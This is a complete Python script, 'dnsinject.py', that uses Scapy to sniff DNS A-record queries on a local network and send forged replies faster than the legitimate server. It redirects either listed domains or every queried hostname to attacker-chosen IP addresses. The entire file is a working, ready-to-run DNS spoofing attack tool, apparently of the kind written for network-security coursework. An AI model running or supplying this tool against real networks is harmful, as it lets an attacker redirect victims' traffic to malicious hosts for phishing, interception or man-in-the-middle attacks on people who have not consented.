"""
dnsinject.py - DNS injection / spoofing tool.

Sniffs DNS A-record queries on the network and immediately replies with a
forged response, racing the legitimate DNS server.

Usage:
    sudo python dnsinject.py [-i <interface>] [-h <hostfile>]

Options:
    -i <interface>   Network interface to listen on (default: Scapy default)
    -h <hostfile>    Newline-delimited file of "ip,hostname" pairs to spoof.
                     If omitted, all A-record queries are spoofed with the
                     local machine's IP.

Hostfile format:
    1.2.3.4,example.com
    5.6.7.8,target.org

Requirements:
    pip install scapy
"""

import sys
import argparse
from scapy.all import (
    IP, UDP, DNS, DNSQR, DNSRR,
    conf, get_if_list, get_if_addr, sniff
)

# Global state
hostmap: dict = {}          # domain (bytes) -> spoofed IP (str)
spoofed_ip: str = "1.1.1.1"
sock = conf.L3socket()      # L3socket is faster than send()/sendp() for racing


def handle_packet(packet):
    """Inspect each sniffed packet; forge a DNS reply when appropriate."""
    global spoofed_ip, sock

    if IP not in packet:
        return

    if DNS not in packet or packet[DNS].qr != 0 or packet[DNSQR].qtype != 1:
        return  # Only interested in DNS A-record queries

    query_domain = packet[DNSQR].qname[:-1]  # strip trailing dot

    if len(hostmap) == 0 or hostmap.get(query_domain):
        # Update spoofed IP for this domain if a mapping exists
        if hostmap.get(query_domain):
            spoofed_ip = hostmap[query_domain]

        ip = IP(dst=packet[IP].src, src=packet[IP].dst)
        udp = UDP(sport=packet[UDP].dport, dport=packet[UDP].sport)
        dns = DNS(
            id=packet[DNS].id,
            qr=1,
            rd=packet[DNS].rd,
            ra=1,
            qd=packet[DNS].qd,
            an=DNSRR(
                rrname=packet[DNS].qd.qname,
                rdata=spoofed_ip,
                ttl=100,
            ),
        )
        sock.send(ip / udp / dns)
        print(f"[+] Spoofed {query_domain.decode()} -> {spoofed_ip}")


def load_hostfile(path: str, iface: str) -> dict:
    """Parse the hostfile and return a domain-to-IP mapping."""
    import os
    if not os.path.isfile(path):
        print(f"[!] Hostfile not found: {path}")
        sys.exit(1)

    with open(path) as f:
        lines = f.read().splitlines()

    # File format: ip,hostname  ->  reverse to  hostname -> ip
    raw = dict(line.split(",") for line in lines if "," in line)
    # Pre-encode domain bytes for faster matching in the hot path
    return {v.encode(): k for k, v in raw.items()}


def start(args):
    global spoofed_ip, hostmap

    interfaces = get_if_list()
    target_iface = conf.iface

    if args.iface:
        if args.iface not in interfaces:
            print(f"[!] Interface '{args.iface}' not found. Available: {interfaces}")
            sys.exit(1)
        target_iface = args.iface

    print(f"[*] Interface : {target_iface}")

    if args.hostfile:
        hostmap = load_hostfile(args.hostfile, target_iface)
        if hostmap:
            print(f"[*] Spoofing {len(hostmap)} domain(s):")
            for domain, ip in hostmap.items():
                print(f"    {domain.decode()} -> {ip}")
        else:
            spoofed_ip = get_if_addr(target_iface)
            print(f"[!] Empty hostfile — spoofing all queries with {spoofed_ip}")
    else:
        spoofed_ip = get_if_addr(target_iface)
        print(f"[*] No hostfile — spoofing all A-record queries with {spoofed_ip}")

    print("[*] Listening for DNS queries (udp port 53)...")
    sniff(iface=target_iface, filter="udp port 53", prn=handle_packet, store=False)


def main():
    parser = argparse.ArgumentParser(
        description="DNS injection tool — forges A-record responses for observed queries.",
        conflict_handler="resolve",
    )
    parser.add_argument("-i", dest="iface", type=str, default=None,
                        help="Network interface (default: system default)")
    parser.add_argument("-h", dest="hostfile", type=str, default=None,
                        help="Hostfile with ip,hostname pairs to spoof")
    args = parser.parse_args()
    start(args)


if __name__ == "__main__":
    main()
